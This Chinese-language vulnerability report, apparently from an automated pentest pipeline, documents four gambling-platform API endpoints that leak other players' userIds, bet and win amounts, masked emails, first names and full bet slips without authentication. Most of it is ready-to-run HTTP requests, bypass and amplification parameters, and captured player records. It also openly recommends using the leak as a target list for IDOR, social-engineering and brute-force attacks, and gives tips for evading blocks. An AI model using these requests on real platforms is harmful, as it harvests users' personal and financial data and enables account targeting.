# platform 系博彩平台 中奖榜/注单榜四端点零凭据批量泄露他人 userId 与资金流水

## 一、结论（一句话）
`/api/v2/casino/last-winners`、`/api/v2/casino/big-winners`、`/api/v2/casino/top-winners`、
`/api/v2/tops/top-winners` 四个读面在**完全无 Authorization / Cookie**时全部返回 200，
回吐他人内部 `userId` 与投注额（bet）/中奖额（win）。其中：

| 端点 | 匿名基线 | 放大能力 | 额外泄露 |
|---|---|---|---|
| `GET /api/v2/casino/last-winners` | 200 / ~47KB / 100 条 / 19 个 userId | `limit` 上限 **100**（1000 → 400） | 游戏名、币种、betsFullSum/winFullSum |
| `GET /api/v2/casino/big-winners`  | 200 / ~45KB / ~99 条 / 19 个 userId | `limit` 上限 **100** | 同上 |
| `GET /api/v2/casino/top-winners`  | 200 / ~41KB / 100 条 | **`limit` 无上限**：100 → 5000 得 **2,032,948B / 4998 个 userId** | `account.user.email`（脱敏前缀）、`firstName`、nickname |
| `GET /api/v2/tops/top-winners`    | `?period=all_time` → 200 / ~79.8KB / 10 条他人**完整注单** | `period` 开关（不带则 185B 全空） | 注单号/couponId/amount/win/currency/status/ts |

定级 medium：不触达余额、不改资金、不构成资金下发通道；但可匿名批量取到玩家内部 userId +
资金画像（top-winners 还有 email 前缀与 firstName），可直接作为 IDOR / 社工 / 定向爆破的
「目标账号清单生成器」。

## 二、前置条件
- **零凭据**：不需要账号、Cookie 或 `Authorization` 头（实测四个端点匿名均 200，代码路径未发 Authorization）。
- **必须直连**：`curl --noproxy '*'`，或 `requests(trust_env=False)`，或
  `urllib.request.build_opener(ProxyHandler({}))`。走代理会改变出口 IP / 被 mitm 改写，干扰采样一致性。
- 普通浏览器 UA + `Accept: application/json`。
- 串行、请求间隔 **≥1.35s**，避免边缘层限速影响采样。
- Host 必须是 platform 后端域（本环境 `platform.<brand>.com`），不是主站前端域。

## 三、复现步骤

### Step 0 负向基线（必做）
```http
GET /api/v1/artexzzq_nonexistent_404probe HTTP/1.1
Host: platform.<brand>.com
User-Agent: <UA>
Accept: application/json
```
实测：`HTTP 200 / 66B / md5=3741d4e9e775f0abd40baa87c1aa8443`
```json
{"status":"error","data":{"messages":[]},"messages":[],"code":404}
```
→ 记住这个 **66B 兜底信封**：该平台未路由请求也回 200，所以**任何 200 都不等于命中**，
必须看 body 结构与字节数。每批采样前都复核一次这条基线。

### Step 1 casino 实时中奖滚动榜（匿名）
```http
GET /api/v2/casino/last-winners?limit=100 HTTP/1.1
Host: platform.<brand>.com
User-Agent: <UA>
Accept: application/json
（不发送 Authorization 头）
```
实测：`200 / 47093B`，`data` 为 list，100 条。字段：
`['id','userId','name','nickname','isHidden','betsFullSum','sum','winFullSum','sumInBaseCurrency','currencySign','roundCurrency','currency','game','producer','identifier','identifier2','hasLive','isDesktop','isMobile','images']`
样本：
```json
{"id":134863722,"userId":321469,"name":"Numa**","sum":70.0,"winFullSum":70,"currency":"EUR","game":"Monopoly Big Baller"}
```
userId 覆盖 19 个不同用户（min 111741 / max 324804）。不带 limit 时 200 / 61108–62546B / 135 条。

```http
GET /api/v2/casino/big-winners?limit=100 HTTP/1.1
Host: platform.<brand>.com
```
实测：`200 / 45351B`，99 条，字段结构同上，19 个不同 userId（min 9249 / max 324536）。
样本：`{"userId":240354,"name":"Vito**","sum":3712.5,"winFullSum":3712.5,"currency":"EUR","game":"Savage Buffalo Spirit Megaways"}`

**上限对照**：这两个端点 `?limit=1000` → `200 / 267B`
```json
{"status":"fail","code":400,"data":{"limit":"This value should be less than or equal to 100."}}
```

### Step 2 casino 历史最高中奖榜（本条最重：limit 无上限 + email 前缀）
```http
GET /api/v2/casino/top-winners?period=all_time&limit=100 HTTP/1.1
Host: platform.<brand>.com
User-Agent: <UA>
Accept: application/json
```
实测：`200 / 41321B`，`data.items` 100 条，每条含
`account.user={userId,email,firstName,nickname,isHidden}` 与
`round.betsFullSumInBaseCurrency` / `winAmountInBaseCurrency`。
样本：
```json
{"id":128897,"winAmountInBaseCurrency":1875.0,
 "round":{"betsFullSumInBaseCurrency":10.0,"game":{"name":"Hot & Spicy Jackpot"}},
 "account":{"user":{"userId":209984,"email":"ales**","firstName":"Ales**"}}}
```
稳定性：两次独立采样（间隔 ≥1.35s）**逐字节相同**，`md5=e8ad38489c3dee95c4d2b9b634ab5174`；
`page=2` 返回同一 md5（服务端忽略 page，放大只能靠 limit）。

**放大实测**：
```http
GET /api/v2/casino/top-winners?period=all_time&limit=5000 HTTP/1.1
Host: platform.<brand>.com
```
实测：`200 / 2,032,948B`，`items=5000`，**4998 个不同 userId**（min 11 / max 324536）。
→ `limit` 在本端点**无任何上限校验**，与同族 last/big winners 的 ≤100 形成明确反差。
因 email/firstName 已是平台侧脱敏（`ales**`）形式，泄露强度按「userId 明文 + 脱敏 PII + 资金额」计。

### Step 3 sport 模块注单榜：period=all_time 是开关
```http
GET /api/v2/tops/top-winners?period=all_time&lang=en HTTP/1.1
Host: platform.<brand>.com
User-Agent: <UA>
Accept: application/json
（不发送 Authorization 头）
```
实测：`200 / 79,804B`，`data.bets` 10 条**他人完整注单**，字段 40+：
`['id','couponId','number','ts','status','type','userId','mode','count_bets','system','value','amount','bonusAmount','fullAmount','freebetAmount','freebetId','freebetType','win','winFull','currency','taxesData','details','bet_id','typeName','isNoCashout', ...]`
样本：
```json
{"id":8284,"couponId":8283,"userId":284660,"amount":164.3,"fullAmount":164.3,
 "win":2510.43,"winFull":2510.43,"currency":"EUR","status":2,"ts":1790245900,"value":15.28}
```
10 条分属 10 个不同 userId（min 50685 / max 319438），amount 合计 376.64、win 合计 5444.10。
同一响应另含 `sportCategories` 18 / `leagues` 27 / `events` 54 / `competitors` 103 / `results` 54。

**对照（关键）**：
| 请求 | 结果 |
|---|---|
| `GET /api/v2/tops/top-winners`（不带 period） | `200 / 185B`，data 各数组全空 |
| `?date=2026-11-09&tz=Europe/Malta` | `200 / 185B`，仍全空 |
| `?period=all_time&lang=en` | `200 / 79,804B`，10 条他人注单 |

→ `period` 是**客户端可控 query 开关**，加上 all_time 即从空集变成他人注单级资金记录。

### Step 4 身份无关性证明（排除「只回自己」）
同一 URL 三态对比：匿名 / 带自有 JWT（uid=324711）/ 带自有 JWT（uid=324766）。
- `last-winners`：匿名与带 JWT 的 userId 集合逐个相同
  `['111741','113070','124656','126997','152874','161617','166668','209984','252963','270243','287338','288634', ...]`，
  逐 id 比对前 30 条 userId 全等；差异字段仅 `{sum, sumInBaseCurrency, currency}`（汇率与时间滚动）。
- `big-winners`：anon / G / H 的 19 个 userId 集合一致（md5 有差只因金额滚动）。
- `top-winners`：anon / G / H 的 100 个 userId 集合一致（anon 与 H 的 md5 完全相同）。
- 四个端点返回名单中**均不含自有 uid**（`has_self=False`）。

→ 证明是**全局榜数据直读**，与请求者身份无关，不是"个人视图"。

## 四、判据（四条全中才成立）
1. Step 0 命中 66B `{code:404}` 兜底信封，且与后续响应字节数明显不同（排除误判）。
2. 四个端点在**未发送 Authorization** 时均 200，且 data 内每条都带非零金额与明文 `userId`。
3. `top-winners` 的 `limit` 100 → 5000 使响应从 ~41KB 放大到 ~2MB、唯一 userId 数 100 → 4998；
   而同族 `last/big winners` 传 `limit=1000` 被 400 `"less than or equal to 100."` 拦下。
4. `tops/top-winners` 带与不带 `period=all_time` 呈 ~79.8KB vs 185B 的明确差别。

## 五、证伪条件
以下任一条成立，则本结论不成立：
- 去掉 Authorization 后返回 401/403 或 274B `apiErrorCode:32` 鉴权墙；
- 返回体只含自有账号数据（名单里出现自身 uid）；
- limit 放大与不带 limit 逐字节相同（参数无效）；
- `period=all_time` 与不带 period 响应一致（开关失效）。

本环境四项均被实测直接否定（四端点匿名全 200、名单不含自身 uid、limit 100→5000 使
41KB→2.03MB 且 uniqUsers 100→4998、period 空→all_time 使 185B→79.8KB）。

## 六、失败时的常见原因
- **401/403 或 `apiErrorCode:32`** → 该部署这批读面已挂鉴权，换端点或先拿会话，别再硬打。
- **全部回 66B `{code:404}`** → 打到未路由兜底：检查 Host 是否 platform 后端域、路径大小写与复数是否对。
- **`limit=5000` 回 400 `"less than or equal to 100."`** → `top-winners` 已补齐与 last/big winners 相同的上限校验，本条最重的放大面已修复。
- **`tops/top-winners` 带 period 仍 185B** → `period` 枚举值改版（多试几个取值），或该 sport 模块本身无数据。
- **返回体只含自己的 uid** → 是个人视图而非全局榜，本结论不成立。
- **走代理导致 `000` / TLS 中断** → 必须 `--noproxy '*'` 直连。
- **返回 200 但 body 是 `{code:404}`** → 典型的「200 但未路由」，务必先看字节数与结构。

## 七、影响边界与复用价值
- 泄露内容：平台内部 `userId`（自增、可枚举）+ 投注额/中奖额/币种/游戏名；
  `top-winners` 额外泄露 `email` 脱敏前缀与 `firstName`；`tops/top-winners` 泄露他人完整注单（含 couponId、status、ts）。
- **不含**余额读写、资金下发、提现能力 → 定 medium，**不得**当作资金链路打通的证据。
- **复用价值**：与同平台 `/api/v2/user/statistics/{userId}`、`/api/v2/bet/search-by-id` 等
  按 userId 取数的 IDOR 面**同一套 userId 空间**，可先把本组端点当「目标账号清单 + 资金画像生成器」，
  再逐一对 IDOR 面取值 / 试访问控制。
- **与同族条目 967（`/api/v2/bonuses/tournaments/last-multiple`）的区别**：那条是赛事排行榜，
  需要 `frontendIdentifiers[]=<品牌标识> + getTop=1&maxTopPlayers=100`；本条是**四条完全不同的 URL、
  不同模块**（casino winners / sport tops），无需任何参数即可 200，且多出「limit 无上限」与
  「period=all_time 开关」两个客户端放大面。两条并存，不是重复。
- 同平台其他品牌部署（`platform.<other-brand>.com`）大概率同源，但**本环境仅在一处实测过**，
  换站需重跑 Step0–Step4 全套判据。

## 八、原始请求样本（保留原样）
```http
GET /api/v2/casino/last-winners?limit=100 HTTP/1.1
Host: platform.<brand>.com
User-Agent: <UA>
Accept: application/json
```
```http
GET /api/v2/casino/big-winners?limit=100 HTTP/1.1
Host: platform.<brand>.com
User-Agent: <UA>
Accept: application/json
```
```http
GET /api/v2/casino/top-winners?period=all_time&limit=100 HTTP/1.1
Host: platform.<brand>.com
User-Agent: <UA>
Accept: application/json
```
```http
GET /api/v2/casino/top-winners?period=all_time&limit=5000 HTTP/1.1
Host: platform.<brand>.com
User-Agent: <UA>
Accept: application/json
```
```http
GET /api/v2/tops/top-winners?period=all_time&lang=en HTTP/1.1
Host: platform.<brand>.com
User-Agent: <UA>
Accept: application/json
```
（以上五条均**不发送 Authorization 头**）

## 九、证据落盘（本环境）
- 目录：`/root/artex/data/tasks/164/i49816/`
- 脚本：`lib.py`、`s0_baseline.py`、`s1_matrix.py`、`s2_full.py`、`s3_params.py`、
  `s4_scale.py`、`s5_deep.py`、`s6_neg.py`、`s7_summary.py`、`s8_final.py`、`s9_confirm.py`
- 原始响应：`casino-last-winners_anon.bin`、`casino-big-winners_anon.bin`、`casino-top-winners_anon.bin` 及各 `.json`
- 采样环境：python3.13 + urllib（`ProxyHandler({})` 强制直连）、UA=$ARTEX_UA、串行 ≥1.35s